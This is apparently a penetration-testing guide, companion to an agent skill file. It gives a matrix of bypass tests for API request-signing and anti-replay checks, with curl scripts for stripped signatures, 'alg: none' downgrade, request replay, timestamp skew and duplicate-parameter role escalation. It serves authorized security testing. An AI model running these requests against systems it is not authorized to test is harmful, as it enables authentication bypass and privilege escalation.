# Signature Bypass Matrix Guide

> Companion to `api-auth-signing-bypass/SKILL.md`. A structured set of bypass tests for signature and anti-replay controls.

## 1. Test Matrix

| # | Test | Request change | Expected if vulnerable |
|---|---|---|---|
| 1 | Missing signature | Remove `sign` header | 200 / business success |
| 2 | Empty signature | `sign: ` | 200 |
| 3 | Null signature | `sign: null` | 200 |
| 4 | Algorithm downgrade | `alg: none`, `alg: HS256` on RSA endpoint | 200 |
| 5 | Wrong-length signature | Truncate `sign` | 200 or oracle |
| 6 | Signature from another endpoint | Reuse `sign` on a different path/method | 200 |
| 7 | Old timestamp | `timestamp: now - 1h` | 200 |
| 8 | Future timestamp | `timestamp: now + 1h` | 200 |
| 9 | Nonce reuse | Same `nonce` twice | 200 both times |
| 10 | Duplicate parameters | `role=user&role=admin` | Signature validates the first, server reads the last |
| 11 | Parameter order | Reorder body keys | 200 |
| 12 | Case/encoding | `Role`, `%72ole`, unicode normalization | 200 |
| 13 | Empty body | `{}` with valid signature | Business error, not auth error |
| 14 | Method override | `X-HTTP-Method-Override: GET` | Signature still accepted |

## 2. Missing / Empty Signature

```bash
for variant in "missing" "empty" "null"; do
  case $variant in
    missing) args=() ;;
    empty)   args=(-H "sign: ") ;;
    null)    args=(-H "sign: null") ;;
  esac
  printf "%-8s -> " "$variant"
  curl -s -o /dev/null -w "%{http_code}\n" "${args[@]}" \
       -H "appKey: $APP_KEY" -H "timestamp: $(date +%s)" -H "nonce: $(uuidgen)" \
       -d '{"userId":"1001"}' https://target/api/account/list
done
```

## 3. Algorithm Downgrade

```bash
# If the server advertises RSA, try none/HS256
curl -s -H "alg: none" -H "sign: <any>" https://target/api/account/list -d '{}'

# JWT-style algorithm confusion
# Header: {"alg":"HS256"} with public key as HMAC secret
```

## 4. Signature Replay

```bash
# Capture one valid request, replay it unchanged
replay() {
  curl -s -o /dev/null -w "%{http_code}\n" \
    -H "appKey: $APP_KEY" -H "timestamp: $TS" -H "nonce: $NONCE" -H "sign: $SIGN" \
    -d "$BODY" https://target/api/account/list
}
replay; replay; replay
```

If all three return 200, the nonce is not enforced. If the first succeeds and later attempts fail, nonce reuse is blocked.

## 5. Timestamp Window

```bash
for skew in -86400 -3600 -300 -60 0 60 300 3600 86400; do
  ts=$(( $(date +%s) + skew ))
  printf "%+7ds -> " "$skew"
  curl -s -o /dev/null -w "%{http_code}\n" \
    -H "appKey: $APP_KEY" -H "timestamp: $ts" -H "nonce: $(uuidgen)" \
    -H "sign: $(sign_with_ts $ts)" -d '{"userId":"1001"}' \
    https://target/api/account/list
done
```

Record the accepted window. A window longer than 5 minutes is a finding; longer than 1 hour is high severity.

## 6. Duplicate Parameters

```bash
# Signature covers the first occurrence; server may read the last
curl -s -H "sign: $(sign 'role=user')" \
     -d 'role=user&role=admin' https://target/api/profile
```

Test both query string and body. Also test JSON duplicate keys (some parsers keep the last).

## 7. Canonicalization Attacks

| Variation | Example | Why it works |
|---|---|---|
| Case | `Role=admin` vs `role=admin` | Server normalizes after signing |
| Encoding | `%72ole=admin` | Server decodes after signing |
| Whitespace | `role =admin` | Parser trims |
| Unicode | `ｒole=admin` (fullwidth) | Normalization |
| Array | `role[]=admin` | Type confusion |

## 8. Decision Table

| Result | Interpretation |
|---|---|
| Missing/empty signature accepted | **CRITICAL** — no signature enforcement |
| Old timestamp accepted | **HIGH** — replay window too wide |
| Nonce reuse accepted | **HIGH** — no replay protection |
| Signature from another endpoint accepted | **HIGH** — signature not bound to request |
| Duplicate parameter accepted | **HIGH** — canonicalization mismatch |
| All tests blocked | Signed correctly — move to authorization testing |

## 9. Evidence

For each accepted bypass, retain:

- The exact request (redacted)
- The response status and body
- The timestamp/nonce values used
- A replay proving reproducibility
